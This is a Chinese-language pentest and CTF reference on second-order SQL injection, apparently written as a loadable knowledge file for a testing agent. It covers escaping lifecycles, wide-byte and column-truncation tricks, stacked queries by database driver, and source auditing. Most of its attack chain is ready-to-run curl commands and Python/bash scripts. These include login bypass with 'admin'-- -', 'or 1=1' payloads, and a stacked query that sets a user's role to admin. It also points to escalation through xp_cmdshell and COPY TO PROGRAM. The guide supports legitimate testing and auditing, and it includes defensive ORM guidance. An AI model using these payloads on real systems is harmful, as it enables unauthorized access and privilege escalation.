---
title: 二次注入与存储型注入
categories: ["web"]
topics: ["二次注入", "堆叠查询", "ORM 转义", "字符集截断", "代码审计"]
signals: ["second-order", "二次注入", "堆叠查询", "truncation", "宽字节"]
load_when: 单点测试无注入但业务存在「写库后再拼接」链路，需要定位存储型/二次注入点时加载
---

# 二次注入与存储型注入

> **适用版本**：MySQL 5.5–8.4 / MariaDB 10.x / MSSQL 2012–2022 / PostgreSQL 9.6–16 / Oracle 11g–19c；PHP 7/8、Java（MyBatis/Hibernate/JPA）、Node（Sequelize/TypeORM/Prisma/Knex）、Python（Django/SQLAlchemy）
> **最后更新**：2026-12-06
> **覆盖**：二次注入的转义生命周期、写入点转义的 4 类失效、读取点拼接的 5 种形态、堆叠查询的方言×驱动矩阵、字符集错位与列截断把转义吃掉、审计中从 sink 反推 source 的定位法
> **参考**：见文末「参考来源」。正文标注（已验证）＝本地复现或文档明确；（需实测）＝依赖目标栈与配置；（仅推测）＝合理但无证据

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：注入点「看起来被防住了」——提交 `id=1'` 只得到类型转换后的 `1` 或空白列表，但把同一个单引号写进**昵称/用户名/订单备注/标签/自定义字段**再打开另一个页面时，SQL 报错或结果集变化。这类点的特征不是「输入被拼接」，而是「**库里的值被拼接**」：第一次写入经过转义，第二次读取没人再转义。

判定的关键动作不是找 payload，而是**找往返**：让一个可识别标记走完「写入 → 存储 → 读取 → 拼接」全程，观察哪一跳之后行为改变。

**5 分钟命令清单（bash）**

```bash
# 0) 写入一个带引号与尖括号的标记，记录提交是否被改写（回显/接口返回）
curl -s -c /tmp/c.txt -b /tmp/c.txt -X POST 'http://T/register' \
     --data-urlencode "username=zzq1'\"><&" --data-urlencode 'password=P@ssw0rd1'

# 1) 用该账号登录并访问所有会「读回自己数据」的页面，逐页看是否出现 SQL 报错
for p in /profile /orders /cart /search /admin/users; do
  printf '%s => ' "$p"
  curl -s -b /tmp/c.txt "http://T${p}" | grep -oiE 'sql syntax|ORA-[0-9]+|SQLSTATE|syntax error' | head -1 || echo clean
done

# 2) 差异对比：把标记换成「结构等价但语义不同」的两个值，看结果集是否变化
#    a) 正常值   b) 含 ' 的值   c) 含 \ 的值
for v in "aaa" "aaa'" 'aaa\'; do
  curl -s -b /tmp/c.txt -X POST 'http://T/profile' --data-urlencode "nickname=${v}" -o /dev/null -w "%{http_code} ${v}\n"
  curl -s -b /tmp/c.txt 'http://T/profile' | md5sum
done

# 3) 长度边界：探测列宽（截断型二次注入的前提）
for n in 8 16 32 64 128 255 1024; do
  s=$(printf 'A%.0s' $(seq $n))
  curl -s -b /tmp/c.txt -X POST 'http://T/profile' --data-urlencode "nickname=${s}" -o /dev/null -w "%{http_code} len=${n}\n"
done

# 4) 多语句可用性：只在读取点真正执行时才有意义，先用只读语句试探
curl -s -b /tmp/c.txt 'http://T/search?q=zzq1%27%3Bselect%201%3B--%20-'
```

**现象 → 推断**

| 现象 | 推断 |
|---|---|
| 注册时 `'` 被转义（回显 `\'`），登录后个人页报 SQL 语法错 | 写入被转义、读取未转义，典型二次注入 |
| 提交值被静默截断（回显变短、长度停在某个固定值） | 列宽限制，具备「截断吃掉转义」的前提 |
| 登录接口用用户名拼 SQL，`admin'-- -` 注册后可直接登入 admin | 用户名参与 WHERE 拼接，二次注入登录绕过 |
| 提交 `a'||(select 1)||'` 后列表多出一条记录 | 读取点把库值拼进表达式而非仅作字面量 |
| 库值里出现 `\` 且长度卡在列宽上限 | 反斜杠可能转义后续闭合引号（需实测 MySQL `sql_mode`） |
| `;select 1` 不报错也不生效 | 多语句被驱动禁用，需换 in-band/盲注路径 |
| 后端报文里出现某 ORM 的 `whereRaw`/`literal`/`${}` 关键字 | 读取点由字符串模板拼 SQL，几乎必然二次注入 |
| 后台管理页出现用户提交的字段后整页 500 | 后台读取点拼接了前台写入的值，跨权限二次注入 |

## 核心知识点

### 1. 生命周期：转义发生在写入，注入发生在读取

以 PHP 为例，两段代码分别属于不同生命周期：

```php
// 写入点（安全）: 转义后进 INSERT，DB 里存的是原始字符
$name = addslashes($_POST['nickname']);           // O'Neil -> O\'Neil（SQL 文本里）
mysqli_query($c, "INSERT INTO users(nickname) VALUES('$name')");
// 库中实际存储: O'Neil  —— 反斜杠被 SQL 解析器消耗掉了

// 读取点（不安全）: 取出来直接拼，谁都没想到要再转义
$row = mysqli_fetch_assoc(mysqli_query($c, "SELECT * FROM users WHERE id=$id"));
mysqli_query($c, "UPDATE logs SET note='{$row['nickname']}'");   // 单引号在此处“重新生效”
```

要点（已验证）：`addslashes` 只影响**当次 SQL 文本**，DB 存的是语义值（原始 `'`），所以「写时转义」对「读时拼接」零保护。二次注入不是转义函数的 bug，是**生命周期错配**。

### 2. 写入点转义为何会失效（4 类）

- **A. 应用层自写替换**：`str_replace(["'", '"'], "", $v)` 只删引号，`\` 与 `0x27` 编码字形（GBK、UTF-8 全角 `＇`）仍在；后续按字节拼接时被字符集解释回引号（需实测字符集）。
- **B. 类型转换假象**：`intval($id)` 之后又用字符串拼接插库，插库时是数字，读出来被当字符串用。
- **C. 转义函数与连接字符集不一致**：`mysql_real_escape_string` 用握手时的字符集判断，而代码在连接后 `SET NAMES gbk`（旧写法），导致宽字节处只对 `'` 加 `\`，`DF 5C` 被当汉字（详见「5. 字符集错位」）。
- **D. 序列化/JSON 中继**：字段以 JSON 存库，读出后 `json_decode` 再拼进 SQL，此时转义层完全缺席（已验证常见于「扩展属性/自定义字段」表）。

### 3. 读取点的拼接形态（5 类）

| 形态 | 典型代码 | 特征 |
|---|---|---|
| 原生字符串拼接 | `"SELECT * FROM t WHERE name='$stored'"` | 最直接，报错即可见 |
| 动态标识符 | `"SELECT * FROM {$stored}"` / `ORDER BY $stored` | 库值当表名列名，无法参数化，必注入 |
| ORM raw | `Model.objects.raw(...)`、`.extra(where=[...])`、`whereRaw`、`sequelize.query`、`$queryRawUnsafe`、`.query(str)` | 框架层直通 SQL，参数化被绕过 |
| 模板插值（非参数） | MyBatis `${}`、Jinja/ERB 里直接嵌 SQL 串 | `${}` 是字符串替换，`#{}`/`?` 才是绑定 |
| 存储过程/视图内拼接 | `EXEC(@sql)`、`PREPARE ... FROM @s`、动态 PL/SQL | 注入点在 DB 内部，WAF 完全看不到 |

（已验证）MyBatis 的 `${}` 与 `#{}` 差异是 Java 侧二次注入第一来源；Django `.extra()` 官方标注「不应对用户输入使用」。

### 4. 堆叠查询：方言 × 驱动矩阵

| 数据库 | 驱动/接口 | 多语句 | 说明 |
|---|---|---|---|
| MySQL | `mysqli_query` | 否 | 只执行首条，`;` 后续被丢弃 |
| MySQL | `mysqli_multi_query` | 是 | 逐结果集取，常用于堆叠 |
| MySQL | PDO_MySQL（默认模拟预处理） | 是 | `PDO::MYSQL_ATTR_MULTI_STATEMENTS` 默认开启 |
| MySQL | PDO + `ATTR_EMULATE_PREPARES=false` | 否 | 走二进制协议，多语句被拒 |
| MySQL | JDBC | 否（默认） | 需 `allowMultiQueries=true`（需实测目标 URL） |
| MSSQL | `mssql_query`/PDO/ODBC | 是 | `;` 分隔多语句默认可用，`WAITFOR`/`EXEC` 常靠它 |
| PostgreSQL | `pg_query`/PDO 模拟预处理 | 是 | 简单查询协议允许 `;` 多语句 |
| PostgreSQL | 原生预处理 | 否 | 单语句约束 |
| Oracle | OCI/`oci_parse` | 否 | 只能单语句；要 PL/SQL 需 `BEGIN ... END;` 且注入点支持 |
| SQLite | `sqlite3_exec`/PDO::exec | 是 | `;` 分离，常被 `ATTACH` 用来写文件 |

判定方法：在**读取点**注入 `';select 1;-- ` 与 `';select 1/0;-- `，前者无变化后者报错，说明语句已被执行，只是结果不显示（需实测）。

### 5. 字符集错位与截断：把转义「吃掉」

- **宽字节（写入侧）**：`SET NAMES gbk` + `mysql_real_escape_string` 时，`%df%27` → `DF 5C 27`，GBK 把 `DF 5C` 读成一个汉字，`27` 变成裸引号存入库；此后任何读取点拼接都会把它当字符串边界（需实测；`mysqli_set_charset('gbk')` 正确设置时失效）。
- **列截断（读取侧）**：非严格模式下，`INSERT` 超长值被静默截断。若截断点正好落在转义反斜杠之后，库中留下 **尾随 `\`**，读取点把它拼成 `'AAAA\'`，反斜杠吃掉闭合引号，后续字节被当 SQL 解析（需实测；MySQL 5.7+ 默认 `STRICT_TRANS_TABLES` 会直接报错）。
- **双重编码**：写入时把 `%27` 当字面量存库，读取点做 `urldecode` 后拼 SQL → 引号复活（需实测业务是否有解码步骤）。
- **UTF-8 全角/兼容字符**：`＇`（U+FF07）在部分后端经 NFKC 归一化变 `'`（仅推测，取决于语言与库版本）。
- **长度截断攻击的构造**：先测列宽 `n`，再构造 `(n-1) 个填充字符 + '`（单引号），使转义后 `\` 恰好落在第 n 字节，引号被截掉。

### 6. 审计定位：从 sink 反推 source

1. **枚举 sink**（写 SQL 的地方）：`query(`、`exec(`、`execute(`、`raw(`、`extra(`、`whereRaw`、`literal(`、`$queryRawUnsafe`、`createNativeQuery`、`prepareStatement` 拼接串、`EXEC(`、`PREPARE`、MyBatis `${}`、模板里的 `SELECT` 字面量。
2. **标注入库点**：`INSERT`/`UPDATE`/`REPLACE` 的参数来源（哪个 HTTP 字段、哪个 session key）。
3. **建数据流**：sink 用到的变量 ← 赋值 ← 查询结果 ← 表 ← 哪个写入点。只有「写入点 ≠ 读取点」才算二次注入；同函数内先转义后拼接是普通注入。
4. **判定转义跳数**：每跳问三件事——是否转义、转义函数是否 charset-aware、是否有截断/序列化。
5. **验证**：用「唯一标记 + 结构字符」写入，再在读取页面看差异，避免静态误报。

```bash
# 审计用的粗筛（在源码根目录执行；先粗后精）
grep -rnE '(query|exec|execute|raw|extra|whereRaw|literal)\s*\(' --include=*.{php,java,js,ts,py} .
grep -rnE '\$\{[^}]*\}' --include=*.{xml,java} . | grep -iE 'select|update|insert|delete'
grep -rnE 'addslashes|mysql_real_escape_string|escape_string|htmlspecialchars' --include=*.php .
```

## 攻击链与解题流程

### Step 1：锁定「往返」链路

**目的**：找到一对 (写入点, 读取点)，且读取点是拼接而非绑定。
**命令**：

```bash
# 用唯一标记走一圈，记录它在每个页面的呈现
mark="zzq$(date +%s)'"
curl -s -b /tmp/c.txt -X POST 'http://T/profile' --data-urlencode "nickname=${mark}" -o /dev/null
curl -s -b /tmp/c.txt 'http://T/profile' | grep -F "zzq"
curl -s -b /tmp/c.txt 'http://T/admin/users?page=1' | grep -F "zzq"
```
**前提**：能注册/登录，或目标允许匿名写入（评论、留言、工单、搜索历史）。
**失败分支**：标记被完全转义或实体化（`&#39;`）→ 该读取点是模板输出而非 SQL，换下一个页面；标记根本没落库 → 写入被丢弃或异步处理。

### Step 2：区分「转义在写」还是「转义在读」

**目的**：确认库中存的是原始字符，还是转义后字符。
**命令**：提交 `a\'`（反斜杠+引号）与 `a'`，观察两页面上报错/结果差异；若有导出/打印/邮件功能，从导出件里看原始字节。
**前提**：有能回显原始数据的出口（导出 CSV、API JSON、日志）。
**失败分支**：两值行为一致 → 读取点做了二次转义或参数化，此路不通，转 Step 3 找别的读点。

### Step 3：构造最小二次 payload

**目的**：先用「改变结果集」的最小结构验证，再谈数据提取。
**命令**：

```bash
# 登录绕过的最小型：注册用户名 admin'-- -   （注释掉后续密码条件）
curl -s -X POST 'http://T/register' --data-urlencode "username=admin'-- -" --data-urlencode 'password=x'
curl -s -X POST 'http://T/login'    --data-urlencode "username=admin'-- -" --data-urlencode 'password=wrong'

# 列表注入的最小结构：让 WHERE 恒真
curl -s -b /tmp/c.txt -X POST 'http://T/profile' --data-urlencode "nickname=x' or 1=1-- -"
curl -s -b /tmp/c.txt 'http://T/orders' | grep -c 'order-row'
```
**前提**：Step 2 已确认库中为原始字符。
**失败分支**：`-- ` 未被识别 → MySQL 用 `#`（URL 编码 `%23`）、MSSQL/PG/Oracle 用 `-- `；仍失败 → 读取点可能把值放进双引号或反引号上下文。

### Step 4：利用——按可用能力分层

**目的**：从「能改语义」升级到「能取数据/能写文件」。
**命令**：

```bash
# 4a) in-band：直接 UNION 回显
# 4b) 盲注：布尔/时间（读取点若在后台页，可用布尔差异）
# 4c) 堆叠：先确认多语句可用（见核心知识点 4）
curl -s -b /tmp/c.txt -X POST 'http://T/profile' \
     --data-urlencode "nickname=x';update users set role='admin' where id=5;-- -"
```
**前提**：读取点所在语句允许 UNION/堆叠；当前 DB 用户有对应权限。
**失败分支**：UNION 列数不符 → 先 `order by n` 探列；堆叠被禁 → 改用时间盲注；权限不足 → 改走文件读写/信息泄露。

### Step 5：影响面确认与验证

**目的**：证明不是「报了语法错但没执行」，并界定权限边界。
**命令**：

```bash
# 用只读、可回滚的方式验证：让某条本来就存在的记录被选中，而不是改数据
curl -s -b /tmp/c.txt 'http://T/search?q=zzq%27%20or%20id%3D1%23' | grep -o 'id="row[0-9]*"'
# 时间侧：对照组（假条件）与实验组（真条件）各 3 次，比较 time_total 中位数
```
**前提**：有可控的对照组。
**失败分支**：无法构造对照组 → 用「结果条数变化」代替时间判定；两者都无 → 只能证明存在报错型注入，标注「需实测影响」。

## 常见变体与绕过

### 变体 A：注册/改密触发的登录绕过

用户名存入 `admin'-- -`，登录查询 `WHERE username='admin'-- -' AND password='...'` → 密码条件被注释。等价写法：`admin'#`、`admin' or '1'='1`、`admin'/**/or/**/1=1#`。判定：用错误密码也能登入，且登入后身份是 admin。

### 变体 B：资料字段进入 UPDATE 的 SET 子句

昵称存成 `x', role='admin' where id=5-- -`，后台「保存资料」执行 `UPDATE users SET nickname='x', role='admin' where id=5-- -', updated_at=...` → 提权（需实测列顺序与是否有额外 SET）。

### 变体 C：日志/审计表回灌

前台写入的 `User-Agent`、搜索词、留言写进日志表，后台「审计日志」页把日志内容拼进查询；payload 在日志页触发，WAF 认为前台输入无害（因为写入点确实转义了）。

### 变体 D：ORM 的 raw/literal 拼接

| 框架 | 危险 API | 安全写法 |
|---|---|---|
| Django | `.raw()`、`.extra(where=[...])`、`RawSQL` | `filter(field=value)` / `annotate` |
| SQLAlchemy | `text(f"...")`、`order_by(text(user))` | `bindparam` / `column.in_()` |
| Sequelize | `sequelize.query(str)`、`where: literal(...)` | `where: {field: value}` |
| TypeORM | `.query(str)`、`where("x=" + v)` | `createQueryBuilder` + `setParameter` |
| Prisma | `$queryRawUnsafe`、`$executeRawUnsafe` | `$queryRaw` 模板标签 |
| Knex | `.whereRaw("id=" + id)` | `.where('id', id)` |
| MyBatis | `${}` | `#{}` |
| Hibernate | `createQuery("... '" + v + "'")` | `setParameter` |

### 变体 E：序列化字段的二次拼接

「标签列表」「权限 ID 列表」以 JSON/逗号串存库，读取时 `implode("','", $ids)` 拼进 `IN ('...')`；写入侧只看「是不是数组」，元素内容未过滤 → 元素里放引号即注入（需实测是否 `intval` 每个元素）。

### 变体 F：Session/缓存中继

登录后把 `username` 写进 session/Redis，后续页面用 `$_SESSION['username']` 拼 SQL。攻击面在注册时（用户名可含引号），触发点在任意页面；重新登录不一定清除，因为 session 存的是原始字符（需实测）。

### 变体 G：绕过读取点转义的错位

读取点若也调了 `addslashes` 却同时存在截断/字符集问题，等价于「转义被吃掉」，手法同核心知识点 5：先测列宽，再构造尾部落地在第 n 字节的反斜杠。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
|---|---|---|
| python | 3.10+ | 编排「写入→读取→断言」全链路 |
| requests | 2.31+ | 会话保持、表单与 JSON 提交 |
| curl | 8.x | 快速手工验证 |
| sqlmap | 1.8.x | 仅对**已定位的直接注入点**自动化；不支持二次注入语义 |
| Burp Suite | 2024.x | 手工重放与比对（Repeater/Comparer） |

（已验证）sqlmap 没有内建二次注入模式，`--second-order` 只适用于它自己发起的「存储→后台」场景且配置繁琐；实践上自己写脚本更可控。

### 模板 1：二次注入链路验证（python）

```python
#!/usr/bin/env python3
"""验证「写入→读取」链路是否存在二次注入。
用法: python3 second_order.py http://T
输出: 每个读取页的 (状态码, 长度, 是否出现 SQL 错误特征)
"""
import re
import sys
import requests

BASE = sys.argv[1]
ERR = re.compile(r"SQL syntax|SQLSTATE|ORA-\d{4,5}|syntax error|unclosed quotation", re.I)
READ_PAGES = ["/profile", "/orders", "/cart", "/notes", "/admin/users"]
MARK = "zzq1'\"`\\<>&"          # 结构字符全覆盖
PROBES = {"clean": "aaa", "quote": "aaa'", "bslash": "aaa\\'", "bracket": "aaa)"}

s = requests.Session()
s.post(f"{BASE}/register", data={"username": "probe_" + MARK, "password": "P@ssw0rd1"}, timeout=10)
s.post(f"{BASE}/login", data={"username": "probe_" + MARK, "password": "P@ssw0rd1"}, timeout=10)

for page in READ_PAGES:
    for name, val in PROBES.items():
        s.post(f"{BASE}/profile", data={"nickname": val}, timeout=10)
        r = s.get(BASE + page, timeout=10)
        hit = ERR.search(r.text) is not None
        print(f"{page:14s} {name:8s} {r.status_code} {len(r.content):7d} sql_error={hit}")
```

### 模板 2：列宽与截断探测（bash）

```bash
#!/usr/bin/env bash
# 用法: ./width_probe.sh http://T /profile nickname
# 找到「提交后长度不再增长」的临界值，即列宽；再据此构造截断 payload
set -u
BASE="$1"; PAGE="$2"; FIELD="$3"
prev=0
for n in 4 8 12 16 20 24 32 48 64 80 128 200 255 512 1024; do
  v=$(head -c "$n" /dev/zero | tr '\0' 'A')
  curl -s -b /tmp/c.txt -X POST "${BASE}${PAGE}" --data-urlencode "${FIELD}=${v}" -o /dev/null
  got=$(curl -s -b /tmp/c.txt "${BASE}${PAGE}" | grep -o 'A\{1,\}' | awk '{print length}' | sort -nr | head -1)
  echo "sent=${n} stored=${got:-?}"
  [ "${got:-0}" -le "$prev" ] 2>/dev/null && echo "  ^ 可能是列宽上限 ${prev}" && break
  prev=${got:-0}
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 把输出转义当 SQL 转义 | 页面显示 `&#39;`，误判已安全 | 看导出件/接口 JSON 里的原始值；`&#39;` 是 HTML 层 |
| 只测一次往返就报洞 | 换页面/换账号后不成立 | 每个读点单独跑 clean/quote 对照，两边比较 |
| 忽略列宽截断 | payload 被截成语法错，误判「不可注入」 | 先跑宽度探测，把 payload 压进剩余空间 |
| 假设堆叠一定可用 | 写了 `;update ...` 却无效果 | 用 `;select 1/0;-- ` 观察报错确认执行 |
| `admin'-- -` 缺尾随空格 | MySQL 里 `--` 后必须跟空白才成注释 | 用 `--%20-`、`#`（`%23`）或 `/* */` |
| 在读点重复转义 | 加 `\` 也没反应 | 试双写 `\\'`，观察是否变化 |
| 期望 sqlmap 自动发现 | 扫完报「not injectable」 | 二次注入必须脚本化编排，sqlmap 只处理直接点 |
| session 中继被忽略 | 注册名干净、老 session 仍带脏值 | 重新注册新账号，用新 session 复测 |

## 进阶方向

- **数据流工具化**：把 sink 列表与写入点做成映射表，用 semgrep/CodeQL 规则固化「库字段 → 拼接」边，减少人工追变量。
- **跨库/跨服务二次注入**：A 服务写 MySQL，B 服务从消息队列取同一字段拼进 MSSQL 查询；转义语义在服务边界断开。
- **ORM 版本差异**：同 API 在不同版本对参数的处理不同（如 `.extra()` 在 Django 3.x 后仍为逃生口），审计时必须核对版本。
- **与 WAF 叠加**：写入侧放行的编码形（宽字节/双重编码）在读取侧重新生效，见 `web-sqli-waf-bypass.md`。
- **利用升级**：堆叠可用时优先 `INTO OUTFILE`/`xp_cmdshell`/`COPY TO PROGRAM`，出网受限时转时间通道，见 `web-sqli-oob-exfil.md`。
- **回归用例**：把每个二次注入点写成「写-读-断言」三条测试，纳入 CI，避免修复后回退。

## 参考来源

1. OWASP WSTG – Testing for SQL Injection — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection（访问于 2026-12-06）
2. OWASP Cheat Sheet – SQL Injection Prevention — https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html（访问于 2026-12-06）
3. PortSwigger – SQL injection cheat sheet — https://portswigger.net/web-security/sql-injection/cheat-sheet（访问于 2026-12-06）
4. MySQL 8.0 Reference – String Literals（反斜杠转义规则） — https://dev.mysql.com/doc/refman/8.0/en/string-literals.html（访问于 2026-12-06）
5. MySQL 8.0 Reference – Server SQL Modes（严格模式与静默截断） — https://dev.mysql.com/doc/refman/8.0/en/sql-mode.html（访问于 2026-12-06）
6. PHP Manual – PDO_MYSQL 常量（`MYSQL_ATTR_MULTI_STATEMENTS`） — https://www.php.net/manual/en/ref.pdo-mysql.php（访问于 2026-12-06）
7. MyBatis – Dynamic SQL（`${}` 与 `#{}` 的差异） — https://mybatis.org/mybatis-3/dynamic-sql.html（访问于 2026-12-06）
8. Django 文档 – QuerySet.extra（已弃用且不应用于用户输入） — https://docs.djangoproject.com/en/5.0/ref/models/querysets/#extra（访问于 2026-12-06）
